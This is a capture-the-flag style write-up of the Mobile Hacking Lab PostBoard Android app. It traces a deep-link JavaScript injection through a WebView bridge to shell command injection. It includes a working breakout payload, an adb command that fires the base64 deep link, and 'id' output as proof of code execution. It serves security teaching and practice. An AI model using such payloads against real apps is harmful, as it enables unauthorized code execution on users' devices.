# PostBoard — WebView to RCE Writeup

**Target:** `com.mobilehackinglab.postboard` (PostBoard)
**Platform:** Android (Mobile Hacking Lab)
**Tools:** jadx, adb
**Vulnerability:** JavaScript Injection (deep link) → `addJavascriptInterface` bridge → OS Command Injection → **RCE**

---

## TL;DR
The app receives messages from the outside through the deep link `postboard://postmessage/<base64>`. The message is decoded and then **concatenated into a JavaScript string** that is executed inside the WebView. The escaping is flawed (only `'` is escaped, `\` is let through), so an attacker can inject their own JS, call the bridge method `WebAppInterface.postCowsayMessage()`, which ultimately executes a shell command (`/bin/sh -c`) with raw input → **command injection / RCE**.

> 📸 **Screenshot 01** — PostBoard app on first launch.
> ![Screenshot 01 - PostBoard home](images/01-app-home.png)

---

## 1. Recon & File Structure (jadx)
Files relevant to this challenge:

| Location                                | Content                                     |
| --------------------------------------- | ------------------------------------------- |
| `AndroidManifest.xml`                   | Entry point + deep link                     |
| `com/MainActivity`                      | WebView config + deep link handler (source) |
| `com/WebAppInterface`                   | JS ↔ native bridge                          |
| `defpackage/CowsayUtil`                 | Shell sink (command injection)              |
| `assets/index.html`, `assets/cowsay.sh` | Web content + script                        |

> 📸 **Screenshot 02** — Project structure in jadx (left panel).
> ![Screenshot 02 - jadx tree](images/02-jadx-tree.png)

---

## 2. Attack Surface — AndroidManifest.xml
`MainActivity` is exported and registers a deep link, so anyone (a browser or another app) can send data to it.

```xml
<activity
    android:name="com.mobilehackinglab.postboard.MainActivity"
    android:exported="true">
    <intent-filter>
        <action android:name="android.intent.action.VIEW"/>
        <category android:name="android.intent.category.DEFAULT"/>
        <category android:name="android.intent.category.BROWSABLE"/>
        <data android:scheme="postboard" android:host="postmessage"/>
    </intent-filter>
</activity>
```
Extra note: `android:debuggable="true"`.

> 📸 **Screenshot 03** — Deep link intent-filter in AndroidManifest.xml.
> ![Screenshot 03 - manifest](images/03-manifest.png)

---

## 3. Code Analysis (Source → Sink)

### 3.1 Source — `MainActivity.handleIntent()`
This is where external input enters and **data turns into JS code**.

```kotlin
private fun handleIntent() {
    val action = intent.action
    val data = intent.data
    if (action != "android.intent.action.VIEW" ||
        data == null ||
        data.scheme != "postboard" ||
        data.host   != "postmessage") return

    try {
        val path = data.path
        val bytes = Base64.decode(path?.drop(1), 8)        // 8 = URL_SAFE
        val message = String(bytes, Charsets.UTF_8)
            .replace("'", "\\'")                           // ❌ only escapes ' , misses \
        binding.webView.loadUrl(
            "javascript:WebAppInterface.postMarkdownMessage('$message')")  // ❌ JS INJECTION
    } catch (e: Exception) {
        binding.webView.loadUrl(
            "javascript:WebAppInterface.postCowsayMessage('${e.message}')")
    }
}
```

URI-to-code mapping:
```
postboard  ://  postmessage  /  <BASE64>
 scheme         host            path
 data.scheme    data.host       data.path → drop(1) → Base64.decode
```

> 📸 **Screenshot 04** — `handleIntent()`: the `replace("'", "\\'")` and `loadUrl("javascript:...")` lines.
> ![Screenshot 04 - handleIntent](images/04-handleintent.png)

### 3.2 Bridge — `MainActivity.setupWebView()`
JavaScript is enabled and the native bridge is opened.

```kotlin
private fun setupWebView(webView: WebView) {
    webView.settings.javaScriptEnabled = true                            // ❌ JS on
    webView.webChromeClient = WebAppChromeClient()
    webView.addJavascriptInterface(WebAppInterface(), "WebAppInterface") // ❌ web → native door
    webView.loadUrl("file:///android_asset/index.html")
}
```

> 📸 **Screenshot 05** — `setupWebView()`: `addJavascriptInterface(...)`.
> ![Screenshot 05 - setupWebView](images/05-setupwebview.png)

### 3.3 Bridge methods — `WebAppInterface`
Every `@JavascriptInterface` method can be called from the JS we control.

```kotlin
@JavascriptInterface fun getMessages(): String { ... }
@JavascriptInterface fun clearCache() { ... }
@JavascriptInterface fun postMarkdownMessage(markdownMessage: String) {
    // markdown → HTML without sanitization (potential XSS)
}
@JavascriptInterface fun postCowsayMessage(cowsayMessage: String) {
    val asciiArt = CowsayUtil.runCowsay(cowsayMessage)   // ← flows into the shell
    ...
}
```

> 📸 **Screenshot 06** — `@JavascriptInterface` methods in `WebAppInterface`.
> ![Screenshot 06 - WebAppInterface](images/06-webappinterface.png)

### 3.4 Sink — `CowsayUtil.runCowsay()`
Input is concatenated raw into `/bin/sh -c` → OS command injection.

```kotlin
fun runCowsay(message: String): String {
    val command = arrayOf("/bin/sh", "-c", "$scriptPath $message")  // ❌ COMMAND INJECTION
    val process = Runtime.getRuntime().exec(command)
    ...
}
```

> 📸 **Screenshot 07** — `runCowsay()`: `Runtime.getRuntime().exec(...)`.
> ![Screenshot 07 - runCowsay](images/07-runcowsay.png)

---

## 4. Root Cause
A single recurring pattern: **external data is treated as code**, built via string concatenation instead of a safe API.

1. `exported="true"` + deep link → external data is allowed in.
2. `loadUrl("javascript:...'$message'...")` + flawed escaping (`\` slips through) → **JS injection**.
3. `addJavascriptInterface` → JS can reach native functions.
4. `exec("/bin/sh","-c","... $message")` → **command injection**.

---

## 5. Proof of Concept (POC)

### 5.1 Breakout logic (payload → after escaping → valid JS)
**Raw payload (M):**
```
\'); WebAppInterface.postCowsayMessage(`; id`); //
```

The app turns `'` → `\'`, then concatenates it:
```
javascript:WebAppInterface.postMarkdownMessage('\\'); WebAppInterface.postCowsayMessage(`; id`); //')
```

How the JS engine reads it:
- `postMarkdownMessage('\\')` → argument is a string containing one `\` (the `\\` is an escaped backslash, then `'` closes the string). **The string closes here.**
- `; WebAppInterface.postCowsayMessage(`; id`)` → our injected call; it uses **backticks** to avoid the `'` filter. The value `"; id"` → `/bin/sh -c "cowsay.sh ; id"` → `id` runs.
- `//')` → `//` comments out the trailing `')` so the JS stays valid.

Key insight: only `'` is escaped, so we use our own `\` to break their escaping.

### 5.2 Step 1 — Generate the base64 payload (URL-safe, because `Base64.decode(..., 8)`)

> 📸 **Screenshot 08** — Generating the base64 payload in the terminal.
> ![Screenshot 08 - generate payload](images/08-gen-base64.png)

### 5.3 Step 2 — Fire the deep link
```bash
adb shell am start -a android.intent.action.VIEW \
  -d "postboard://postmessage/XCcpOyBXZWJBcHBJbnRlcmZhY2UucG9zdENvd3NheU1lc3NhZ2UoYDsgaWRgKTsgLy8=" \
  com.mobilehackinglab.postboard
```

> 📸 **Screenshot 09** — Running `adb am start`.
> ![Screenshot 09 - adb am start](images/09-adb-fire.png)

### 5.4 Step 3 — Result (RCE proof)
`decode` succeeds → enters `try` → our JS runs → `postCowsayMessage("; id")` → `runCowsay` executes `cowsay.sh ; id`. The output of `id` (uid=...) appears as a new message on the board = proof of **Remote Code Execution** in the app context.

> 📸 **Screenshot 10** — `id` output (uid=...) shown in the app = RCE proof.
> ![Screenshot 10 - RCE proof](images/10-rce-proof.png)

---

## Appendix — Screenshot Checklist
Create a `screenshots/` folder next to this file, then fill it with:

| File | What to capture |
|---|---|
| `01-app-home.png` | PostBoard initial screen |
| `02-jadx-tree.png` | Project structure in jadx |
| `03-manifest.png` | Deep link intent-filter in manifest |
| `04-handleintent.png` | `handleIntent()` (escaping + loadUrl) |
| `05-setupwebview.png` | `addJavascriptInterface` |
| `06-webappinterface.png` | `@JavascriptInterface` methods |
| `07-runcowsay.png` | `exec("/bin/sh","-c",...)` |
| `08-gen-base64.png` | Generating the payload |
| `09-adb-fire.png` | `adb am start` |
| `10-rce-proof.png` | `id` output in the app |
